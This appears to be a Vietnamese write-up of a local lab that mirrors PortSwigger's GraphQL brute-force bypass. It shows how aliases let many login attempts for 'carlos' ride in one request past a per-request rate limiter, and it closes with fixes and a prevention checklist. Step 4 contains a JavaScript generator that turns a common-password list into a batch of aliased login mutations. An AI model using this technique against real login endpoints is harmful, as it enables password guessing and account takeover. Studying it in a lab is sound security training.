# Bypass cơ chế chống brute-force của GraphQL

## 1. Nguồn gốc và mục tiêu

Lab local này mô phỏng [lab GraphQL brute-force protection bypass của PortSwigger](https://portswigger.net/web-security/graphql/lab-graphql-brute-force-protection-bypass).

Tài liệu tham khảo về alias trong writeup đối chiếu với tài liệu chính thức [What is GraphQL? - Aliases](https://portswigger.net/web-security/graphql/what-is-graphql#aliases).

Mục tiêu là sử dụng GraphQL aliases để thử nhiều mật khẩu của `carlos` trong cùng một HTTP request, qua đó vượt qua rate limiter chỉ đếm số request.

Trong bản local, mật khẩu đúng của Carlos là `michael` để kết quả có thể tái hiện ổn định.

## 2. Build và khởi động lab

Mở terminal tại thư mục chứa `docker-compose.yml` của topic `GraphQL`:

```powershell
docker compose up --build -d
```

Mở lab:

```text
http://localhost:8402
```

Dừng topic:

```powershell
docker compose down
```

## 3. Root cause và phân tích source code lỗi

Ứng dụng giới hạn số lượng HTTP request, nhưng không giới hạn số lần thực thi resolver `login` bên trong một GraphQL document.

Source chính nằm tại [`app/graphql.php`](app/graphql.php). Luồng xử lý có hai nhánh:

1. Request login thông thường: rate limiter được kiểm tra.
2. Request chứa nhiều aliases: mỗi alias được xử lý trong vòng lặp mà không tăng hoặc kiểm tra `login_attempts`.

### 3.1. Rate limiter chỉ đếm HTTP request

Ở nhánh login thông thường, ứng dụng dọn các timestamp cũ rồi chặn sau 5 request trong 10 giây:

```php
$now = time();
$_SESSION['login_attempts'] = array_values(array_filter(
    $_SESSION['login_attempts'] ?? [],
    static fn (int $timestamp): bool => $timestamp > $now - 10
));

if (count($_SESSION['login_attempts']) >= 5) {
    gql_json(errors: [['message' => 'Too many requests']]);
}

$_SESSION['login_attempts'][] = $now;
```

Đoạn code này chỉ được chạy khi parser không tìm thấy danh sách nhiều alias. Vì vậy, nó đang đồng nhất một HTTP request với một lần thử đăng nhập.

### 3.2. Alias tạo ra nhiều lần gọi resolver

Parser nhận diện các mutation `login` trong query:

```php
preg_match_all(
    '/(?:\b([A-Za-z_][A-Za-z0-9_]*)\s*:\s*)?login\s*.../i',
    $query,
    $matches,
    PREG_SET_ORDER
);
```

Sau đó ứng dụng lặp qua toàn bộ kết quả:

```php
$result = [];

foreach ($matches as $match) {
    $alias = $match[1] !== '' ? $match[1] : 'login';

    // Extract username and password from this alias.
    $ok = strtolower($username) === 'carlos'
        && $password === 'michael';

    $result[$alias] = [
        'token' => $ok ? bin2hex(random_bytes(12)) : null,
        'success' => $ok,
    ];
}
```

Vòng lặp này thực hiện nhiều credential checks nhưng không gọi lại rate limiter. Đây là điểm logic sai và cũng là brute-force sink của lab.

Alias là tên thay thế cho một field trong response. Tên alias không làm thay đổi resolver được gọi; vì vậy nhiều alias vẫn gọi cùng resolver `login` nhiều lần trong một GraphQL document. Parser local chấp nhận tên alias GraphQL hợp lệ như `attempt0`, `bruteforce0` hoặc `password23`.

### 3.3. Data flow

```mermaid
flowchart LR
    A["Candidate passwords"] --> B["GraphQL aliases"]
    B --> C["One HTTP POST /graphql/v1"]
    C --> D["Rate limiter counts one request"]
    C --> E["Many login resolver executions"]
    E --> F["One alias returns success true"]
    F --> G["Recover Carlos password"]
    G --> H["Normal login"]
    H --> I["Lab solved"]
```

## 4. Reproduce từng bước

### Step 1 - Xác định request login bình thường

Mở **My account**, nhập một mật khẩu sai cho `carlos`, sau đó bắt request bằng Burp.

Request GraphQL rút gọn:

```json
{
  "query": "mutation login($input: LoginInput!) { login(input: $input) { token success } }",
  "operationName": "login",
  "variables": {
    "input": {
      "username": "carlos",
      "password": "wrong"
    }
  }
}
```

Mục đích của bước này là xác định mutation, tên input và các field response mà ứng dụng chấp nhận.

![Request login cơ bản với mật khẩu sai và response success false](assets/step-01-baseline-login.png)

### Step 2 - Xác nhận rate limit

Gửi nhiều request sai trong Burp Repeater. Sau khi vượt ngưỡng, server trả về:

```json
{
  "errors": [
    {
      "message": "Too many requests"
    }
  ]
}
```

Kết quả này cho thấy defense đang áp dụng ở cấp HTTP request. Đây là manh mối để kiểm tra liệu một request GraphQL có thể chứa nhiều lần thử hay không.

Ảnh dưới đây ghi lại request login với mật khẩu sai và response `Too many requests` sau khi vượt ngưỡng rate limit:

![Response Too many requests sau khi vượt rate limit](assets/step-02-rate-limit.png)

### Step 3 - Hiểu cơ chế GraphQL alias

Alias đổi tên key trong response nhưng không đổi resolver được thực thi.

Ví dụ:

```graphql
mutation {
  attempt0: login(input: {username: "carlos", password: "wrong1"}) {
    token
    success
  }
  attempt1: login(input: {username: "carlos", password: "wrong2"}) {
    token
    success
  }
}
```

Request HTTP chỉ có một lần gửi, nhưng GraphQL xử lý hai lời gọi `login` độc lập. Response sẽ chứa hai key `attempt0` và `attempt1`.

### Step 4 - Dùng script tạo hàng loạt alias

Để dò password ta cần tạo một GraphQL request lớn với nhiều alias. Việc viết thủ công hàng chục hoặc hàng trăm mutation rất dễ sai, vì vậy PortSwigger khuyến nghị dùng script để sinh request.

Script dưới đây dùng đúng danh sách password của authentication labs, tạo một alias `bruteforceN` cho mỗi password và copy phần mutation vào clipboard:

````javascript
const passwords = `
123456,password,12345678,qwerty,123456789,12345,1234,111111,1234567,
dragon,123123,baseball,abc123,football,monkey,letmein,shadow,master,
666666,qwertyuiop,123321,mustang,1234567890,michael,654321,superman,
1qaz2wsx,7777777,121212,000000,qazwsx,123qwe,killer,trustno1,jordan,
jennifer,zxcvbnm,asdfgh,hunter,buster,soccer,harley,batman,andrew,
tigger,sunshine,iloveyou,2000,charlie,robert,thomas,hockey,ranger,
daniel,starwars,klaster,112233,george,computer,michelle,jessica,pepper,
1111,zxcvbn,555555,11111111,131313,freedom,777777,pass,maggie,159753,
aaaaaa,ginger,princess,joshua,cheese,amanda,summer,love,ashley,nicole,
chelsea,biteme,matthew,access,yankees,987654321,dallas,austin,thunder,
taylor,matrix,mobilemail,mom,monitor,monitoring,montana,moon,moscow
`.replace(/\s+/g, '').split(',');

const query = passwords
    .map((password, index) => `
bruteforce${index}: login(input: {
    password: "${password}",
    username: "carlos"
}) {
    token
    success
}
`.trim())
    .join('\n');

copy(query);
console.log('The query has been copied to your clipboard.');
````

Cách chạy script:

1. Mở lab trong Burp Browser.
2. Nhấp chuột phải trên trang và chọn **Inspect**.
3. Chọn tab **Console**.
4. Dán script, sau đó nhấn **Enter**.
5. Dán phần mutation đã được copy vào tab **Repeater** và đặt nó trong một request GraphQL hợp lệ.

Ảnh dưới đây ghi lại việc script được chạy trong Console và thông báo request đã được copy vào clipboard:

![Script tạo GraphQL aliases trong Burp Browser Console](assets/step-04-alias-script.png)

Lưu ý: script chỉ tạo phần GraphQL mutation; nó không tự gửi request. Việc gửi request được thực hiện trong Repeater để người học có thể quan sát request và response.

### Step 5 - Gửi mutation brute-force

Sau step 4 ta tạo được một alias cho mỗi mật khẩu trong danh sách password của PortSwigger kiểu:

```
bruteforce0:login(input:{password: "123456", username: "carlos"}) {
        token
        success
    }


bruteforce1:login(input:{password: "password", username: "carlos"}) {
        token
        success
    }


bruteforce2:login(input:{password: "12345678", username: "carlos"}) {
        token
        success
    }


bruteforce3:login(input:{password: "qwerty", username: "carlos"}) {
        token
        success
    }


bruteforce4:login(input:{password: "123456789", username: "carlos"}) {
        token
        success
    }
....

```

Payload này được sử dụng vì mỗi alias tạo ra một credential attempt nhưng toàn bộ document vẫn nằm trong một HTTP request. Field `success` được yêu cầu để dễ xác định alias nào đúng.

Trong request được tạo bởi script, alias `bruteforce23` tương ứng với password `michael`. Chỉ cần tìm object có `"success": true` trong response để xác định alias thành công.

### Step 6 - Xác định alias thành công

Gửi mutation trong Burp và tìm response có:

```json
"success": true
```

Alias tương ứng cho biết mật khẩu chính xác. Với bản local, mật khẩu là:

```text
michael
```

Ảnh dưới đây chứng minh trực tiếp alias `bruteforce23` thử password `michael` và response trả về `"success": true` cùng token hợp lệ:

![Alias bruteforce23 trả về success true](assets/step-06-alias-success.png)

### Step 7 - Đăng nhập bình thường

Sử dụng credential đã khôi phục:

```text
carlos:michael
```

Ứng dụng chấp nhận đăng nhập và hiển thị banner **Lab solved**.

Ảnh xác nhận đăng nhập thành công bằng credential đã khôi phục:

![Đăng nhập thành công bằng tài khoản Carlos](assets/step-06-login-success.png)

## 5. Secure reference và hướng dẫn fix

Đối chiếu với [`secure-reference/graphql.php`](secure-reference/graphql.php).

Rate limit an toàn cần tính đến số lượng credential attempts và query cost, không chỉ số HTTP request:

```php
if ($operationContainsManyLoginFields || $queryCost > 20) {
    http_response_code(429);
    exit('Too many requests');
}
```

Các biện pháp cần kết hợp:

- Rate limit theo account/username, IP/origin và tổng số credential attempts.
- Từ chối hoặc giới hạn nghiêm ngặt aliases trên authentication mutation.
- Enforce GraphQL depth limit và query-complexity budget.
- Sử dụng MFA, account lockout có kiểm soát và monitoring.
- Không coi một GraphQL document là một login attempt duy nhất.

## 6. Prevention checklist

- Đếm số lần resolver authentication được thực thi, không chỉ số HTTP request.
- Áp dụng throttling theo account, identity và origin.
- Chặn alias-heavy authentication mutations.
- Enforce query depth và complexity limits.
- Giữ response lỗi đăng nhập đồng nhất để giảm khả năng enumeration.
- Bổ sung MFA và cảnh báo khi có nhiều credential failures.
